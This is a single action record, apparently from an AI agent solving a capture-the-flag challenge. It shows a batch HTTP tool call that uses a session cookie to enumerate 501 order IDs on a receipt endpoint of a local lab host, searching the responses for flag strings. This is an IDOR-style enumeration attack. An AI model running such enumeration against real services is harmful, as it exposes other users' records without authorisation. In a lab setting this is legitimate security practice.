# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~30s, 遍历501个order_id的receipt端点寻找flag","directly_call_identifier":"batch_fuzz_order_receipt_300000_300500","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32772","concurrent":20,"exclude-code":"404","headers":"Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.apL8ZQ.i3OuzfxuCoescuBL9sPhp__PyBc","https":"auto","max-body-size":1000,"method":"GET","redirect-times":0,"regexp-match":"flag\\{|FLAG\\{|CTF\\{","timeout":10}}
```

